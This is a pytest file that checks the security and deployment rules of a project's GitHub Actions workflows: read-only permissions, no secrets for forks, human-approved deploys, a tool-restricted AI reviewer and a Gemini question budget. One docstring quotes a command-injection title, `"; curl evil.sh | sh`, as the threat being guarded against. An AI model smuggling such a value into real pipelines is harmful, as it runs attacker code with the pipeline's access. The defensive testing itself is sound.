"""The pipeline is code that can deploy to AWS, so its promises are tested like any other code's."""

import json
import os
import re
import subprocess
import sys
from datetime import datetime
from pathlib import Path
from typing import Any

import pytest
import yaml

from eval.run import GEMINI_QUESTIONS_PER_MINUTE, NOT_SCORED, QUICK, rows
from scripts import gemini_budget
from scripts.review_verdict import verdict

ROOT = Path(__file__).parent.parent
FOLDER = ROOT / ".github" / "workflows"
FILES = sorted(FOLDER.glob("*.yml"))


def load(name: str) -> dict[str, Any]:
    workflow = yaml.safe_load((FOLDER / name).read_text(encoding="utf-8"))
    workflow["on"] = workflow.pop(True, workflow.get("on"))  # YAML 1.1 reads the word "on" as true
    return workflow


CI, DEPLOY, REVIEW, GEMINI = load("ci.yml"), load("deploy.yml"), load("ai-review.yml"), load("gemini.yml")
ALL = (CI, DEPLOY, REVIEW, GEMINI)


def commands(job: dict[str, Any]) -> str:
    return "\n".join(step.get("run", "") for step in job["steps"])


# Every workflow


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.name)
def test_a_workflow_can_only_read_unless_a_job_says_more(path: Path) -> None:
    workflow = load(path.name)
    assert workflow["permissions"] == {"contents": "read"}
    for job in workflow["jobs"].values():
        assert job.get("permissions", {}).get("contents", "read") == "read"


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.name)
def test_code_from_strangers_never_runs_with_secrets(path: Path) -> None:
    assert "pull_request_target" not in load(path.name)["on"]


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.name)
def test_no_text_from_a_pull_request_is_pasted_into_a_script(path: Path) -> None:
    """A title such as `"; curl evil.sh | sh` would run. Values go through env, where they stay text."""
    for job in load(path.name)["jobs"].values():
        for step in job.get("steps", []):
            assert "${{" not in step.get("run", "")


def test_no_long_lived_aws_key_is_used_anywhere() -> None:
    text = "".join(p.read_text(encoding="utf-8") for p in FILES)
    assert not re.search(r"aws-access-key-id|AWS_SECRET", text, re.IGNORECASE)


# Checks


def test_every_check_runs_on_a_pull_request_without_aws_or_secrets() -> None:
    assert "pull_request" in CI["on"]
    assert "secrets." not in (FOLDER / "ci.yml").read_text(encoding="utf-8")
    jobs = CI["jobs"]
    assert {"python", "eval-gate", "page", "infra"} <= jobs.keys()
    assert "pytest -q" in commands(jobs["python"])
    assert "python -m eval.run --gate" in commands(jobs["eval-gate"])
    assert "npx cdk synth -q" in commands(jobs["infra"])


def test_the_pipeline_tests_on_the_database_version_that_runs_on_aws() -> None:
    """And never on the bundled one, which crashes on half of GitHub's machines."""
    aurora = re.search(r"AuroraPostgresEngineVersion\.VER_(\d+)_", (ROOT / "infra/lib/database.ts").read_text("utf-8"))
    jobs = [CI["jobs"][name] for name in ("python", "eval-gate", "page")]
    for job in [*jobs, DEPLOY["jobs"]["live-eval"], GEMINI["jobs"]["ask"]]:
        assert job["services"]["postgres"]["image"].endswith(f"-pg{aurora[1]}")
        assert "TEST_DATABASE_URL" in str(job)


def test_a_gate_behind_a_pipe_still_fails_the_step() -> None:
    """`command | tee file` succeeds whenever tee does. GitHub adds pipefail only when the step names bash."""
    for workflow in ALL:
        for job in workflow["jobs"].values():
            for step in job.get("steps", []):
                if "| tee" in step.get("run", ""):
                    assert step.get("shell") == "bash" or "PIPESTATUS" in step["run"], step


# Deployment


def test_every_job_has_a_time_limit() -> None:
    """GitHub's own is 6 hours. One machine that dies would block every deploy behind it for that long."""
    jobs = [job for workflow in ALL for job in workflow["jobs"].values() if "uses" not in job]
    assert len(jobs) >= 9
    assert all(job.get("timeout-minutes", 360) <= 45 for job in jobs)


def test_only_main_is_deployed_and_never_twice_at_once() -> None:
    assert DEPLOY["on"]["push"] == {"branches": ["main"]}
    assert "pull_request" not in DEPLOY["on"]
    assert DEPLOY["concurrency"].get("cancel-in-progress", False) is False
    assert DEPLOY["concurrency"]["group"].endswith("|| 'deploy-dev' }}")  # the same lock for every run started by hand


def test_the_checks_of_a_merge_do_not_wait_for_someone_to_approve_a_deploy() -> None:
    assert DEPLOY["concurrency"]["group"].startswith("${{ github.event_name == 'push' && github.run_id ")


def test_a_merge_never_spends_money_or_touches_aws() -> None:
    """Scoring is a choice made each time, and it's on unless someone switches it off."""
    assert DEPLOY["jobs"]["live-eval"]["if"].startswith("github.event_name == 'workflow_dispatch' && ")
    assert DEPLOY["on"]["workflow_dispatch"]["inputs"]["score"]["default"] is True


def test_a_version_that_was_not_scored_says_so_where_it_is_approved() -> None:
    steps = DEPLOY["jobs"]["live-eval"]["steps"]
    assert [s["if"] for s in steps if "eval.run" in s.get("run", "")] == ["inputs.score"]
    assert [s["if"] for s in steps if "NOT scored" in s.get("run", "")] == ["${{ !inputs.score }}"]


def test_nothing_is_deployed_before_the_checks_the_scores_and_the_approval() -> None:
    jobs = DEPLOY["jobs"]
    assert jobs["checks"]["uses"] == "./.github/workflows/ci.yml"
    assert jobs["live-eval"]["needs"] == "checks"
    assert jobs["deploy"]["needs"] == "live-eval"
    assert "python -m eval.run --gate" in commands(jobs["live-eval"])
    assert jobs["deploy"]["environment"] == "dev"  # GitHub holds the job here until a person approves
    # A condition such as always() would run the job even after a failed gate.
    assert not re.search(r"always|failure|cancelled", jobs["deploy"]["if"])


def test_the_job_without_approval_uses_the_weaker_role() -> None:
    jobs = DEPLOY["jobs"]
    assert "AWS_CHECK_ROLE_ARN" in str(jobs["live-eval"]) and "AWS_DEPLOY_ROLE_ARN" not in str(jobs["live-eval"])
    assert "cdk deploy" not in commands(jobs["live-eval"])


def test_the_scores_are_measured_with_the_guardrail_that_is_deployed() -> None:
    """Without its ID the app would quietly fall back to the rules alone, and the gate would score something else."""
    steps = [s.get("run", "") for s in DEPLOY["jobs"]["live-eval"]["steps"]]
    find = next(i for i, run in enumerate(steps) if "GUARDRAIL_ID=" in run)
    assert 'test -n "$id"' in steps[find]
    assert find < next(i for i, run in enumerate(steps) if "eval.run --gate" in run)


def test_the_environments_match_the_ones_aws_trusts() -> None:
    """infra/lib/github-roles.ts names the same two. A typo on either side would only show up as a failed sign-in."""
    roles = (ROOT / "infra" / "lib" / "github-roles.ts").read_text(encoding="utf-8")
    assert "role('CheckRole', `${stage}-check`)" in roles and "role('DeployRole', stage)" in roles
    assert DEPLOY["jobs"]["live-eval"]["environment"] == "dev-check"


# AI review


def review_job() -> dict[str, Any]:
    return REVIEW["jobs"]["review"]


def test_the_reviewer_can_comment_but_not_push_merge_or_run_things() -> None:
    assert review_job()["permissions"] == {"contents": "read", "pull-requests": "write"}
    args = next(s for s in review_job()["steps"] if s.get("id") == "claude")["with"]["claude_args"]
    tools = re.search(r'--allowedTools "([^"]+)"', args)[1].split(",")
    shell = {t for t in tools if t.startswith("Bash")}
    assert shell == {"Bash(gh pr diff:*)", "Bash(gh pr view:*)"}
    assert not {"Write", "Edit", "Bash"} & set(tools)


def test_a_pull_request_cannot_change_the_rules_it_is_reviewed_by() -> None:
    checkout = review_job()["steps"][0]
    assert checkout["with"]["ref"] == "${{ github.event.pull_request.base.sha }}"
    assert "head.repo.full_name == github.repository" in review_job()["if"]


def test_the_review_form_is_valid_and_matches_what_the_verdict_reads() -> None:
    args = next(s for s in review_job()["steps"] if s.get("id") == "claude")["with"]["claude_args"]
    schema = json.loads(re.search(r"--json-schema '(.+)'", args)[1])
    finding = schema["properties"]["findings"]["items"]
    assert set(finding["required"]) == {"severity", "file", "line", "problem"}
    assert "blocking" in finding["properties"]["severity"]["enum"]


def finding(severity: str) -> dict[str, Any]:
    return {"severity": severity, "file": "app/store.py", "line": 90, "problem": "No workspace filter."}


@pytest.mark.parametrize(
    ("review", "code"),
    [
        (json.dumps({"findings": []}), 0),
        (json.dumps({"findings": [finding("note")]}), 0),
        (json.dumps({"findings": [finding("note"), finding("blocking")]}), 1),
        ("", 1),  # skipped or crashed
    ],
)
def test_only_a_blocking_finding_or_a_missing_review_fails_the_check(review: str, code: int) -> None:
    assert verdict(review)[0] == code


def test_the_verdict_runs_as_a_plain_script() -> None:
    """The review job installs nothing, so this file may only use the standard library."""
    done = subprocess.run(
        [sys.executable, "-I", "-S", str(ROOT / "scripts" / "review_verdict.py")],
        env={**os.environ, "REVIEW": json.dumps({"findings": [finding("blocking")]})},
        capture_output=True,
        text=True,
    )
    assert done.returncode == 1
    assert "1 blocking" in done.stdout


# Real answers from Gemini's free API


def asking() -> dict[str, Any]:
    return next(s for s in GEMINI["jobs"]["ask"]["steps"] if s.get("id") == "answers")


def test_a_fork_never_gets_the_gemini_key() -> None:
    assert GEMINI["jobs"]["ask"]["if"].endswith("github.event.pull_request.head.repo.full_name == github.repository")
    holders = [s.get("id") for s in GEMINI["jobs"]["ask"]["steps"] if "secrets.GEMINI_API_KEY }}" in str(s)]
    assert holders == ["answers"]  # the budget step only learns whether there is one


def test_only_a_change_that_can_change_an_answer_uses_up_questions() -> None:
    assert GEMINI["on"].keys() == {"pull_request", "schedule", "workflow_dispatch"}
    assert {"app/**", "eval/**", "requirements*.txt"} <= set(GEMINI["on"]["pull_request"]["paths"])


def test_gemini_is_asked_by_one_run_at_a_time_and_only_within_the_budget() -> None:
    assert GEMINI["concurrency"] == {"group": "gemini"}  # no branch in the name: the limit belongs to the whole project
    assert asking()["if"] == "steps.budget.outputs.ask == 'true'"
    assert GEMINI_QUESTIONS_PER_MINUTE < 15
    assert (len(QUICK), len(rows("golden.jsonl"))) == (gemini_budget.PULL_REQUEST, gemini_budget.FULL)
    assert set(QUICK) <= {case["id"] for case in rows("golden.jsonl")}


def test_a_pull_request_asks_the_short_set_without_a_judge() -> None:
    assert asking()["env"]["SIZE"] == "${{ github.event_name == 'pull_request' && '--quick' || '' }}"
    assert "python -m eval.run --gate $SIZE" in asking()["run"]


def test_a_busy_model_is_neither_a_pass_nor_a_failure() -> None:
    """Then "ask" writes no result, and GitHub skips the job that gives the verdict."""
    cases = dict(re.findall(r"^\s*(\d+)\) (.+) ;;$", asking()["run"], re.MULTILINE))
    assert "result=right" in cases["0"] and "result=wrong" in cases["1"]
    assert "::warning" in cases[str(NOT_SCORED)] and "result=" not in cases[str(NOT_SCORED)]
    right = GEMINI["jobs"]["right"]
    assert (right["needs"], right["if"]) == ("ask", "needs.ask.outputs.result != ''")
    assert commands(right) == 'test "$RESULT" = right'


NOON = datetime.fromisoformat("2026-12-17T12:00:00-08:00")  # in California


def earlier(run_id: int, event: str = "pull_request", at: str = "2026-12-17T10:00:00Z", **more: Any) -> dict[str, Any]:
    return {"id": run_id, "event": event, "run_started_at": at, "conclusion": "success", "run_attempt": 1, **more}


@pytest.mark.parametrize(
    ("runs", "used"),
    [
        ([earlier(1), earlier(2, "schedule")], 52),
        ([earlier(1, run_attempt=3)], 36),  # "Re-run" keeps the number of the run
        ([earlier(1, conclusion="cancelled")], 12),  # it may have asked everything before it was stopped
        ([earlier(1, conclusion="skipped")], 0),  # from a fork
        ([earlier(1, at="2026-12-17T07:59:00Z")], 0),  # yesterday in California
        ([earlier(11, conclusion=None)], 0),  # waits behind this one
        ([earlier(10, conclusion=None, run_attempt=2)], 12),  # this one, started again
    ],
)
def test_the_budget_counts_what_the_runs_of_the_day_may_have_asked(runs: list[dict[str, Any]], used: int) -> None:
    attempt = next((r["run_attempt"] for r in runs if r["id"] == 10), 1)
    assert gemini_budget.asked_today(runs, 10, attempt, NOON) == used


def test_a_run_that_would_pass_the_daily_budget_does_not_start() -> None:
    env = {"GITHUB_RUN_ID": "99", "GITHUB_RUN_ATTEMPT": "1", "GITHUB_EVENT_NAME": "pull_request"}
    assert gemini_budget.decide(env, [earlier(n) for n in range(9)], NOON)[0]
    assert not gemini_budget.decide(env, [earlier(n) for n in range(10)], NOON)[0]
    assert not gemini_budget.decide({**env, "GITHUB_EVENT_NAME": "schedule"}, [earlier(n) for n in range(7)], NOON)[0]


@pytest.mark.parametrize("env", [{"HAS_KEY": "false"}, {"HAS_KEY": "true", "GITHUB_API_URL": "http://127.0.0.1:1"}])
def test_without_a_key_or_a_count_nothing_is_asked_and_it_says_so(env: dict[str, str], tmp_path: Path) -> None:
    """It runs before anything is installed, so this also shows that the standard library is enough."""
    files = {name: tmp_path / name for name in ("GITHUB_OUTPUT", "GITHUB_STEP_SUMMARY")}
    given = {"GITHUB_REPOSITORY": "a/b", "GITHUB_TOKEN": "t", **{k: str(v) for k, v in files.items()}, **env}
    script = str(ROOT / "scripts" / "gemini_budget.py")
    flags = ["-I", "-S"] if os.name != "nt" else ["-I"]  # Windows keeps its time zones in a package
    done = subprocess.run(
        [sys.executable, *flags, script], env={**os.environ, **given}, capture_output=True, text=True, check=True
    )
    assert done.stdout.startswith("::warning")
    assert files["GITHUB_OUTPUT"].read_text("utf-8") == "ask=false\n"
    assert "NOT SCORED" in files["GITHUB_STEP_SUMMARY"].read_text("utf-8")
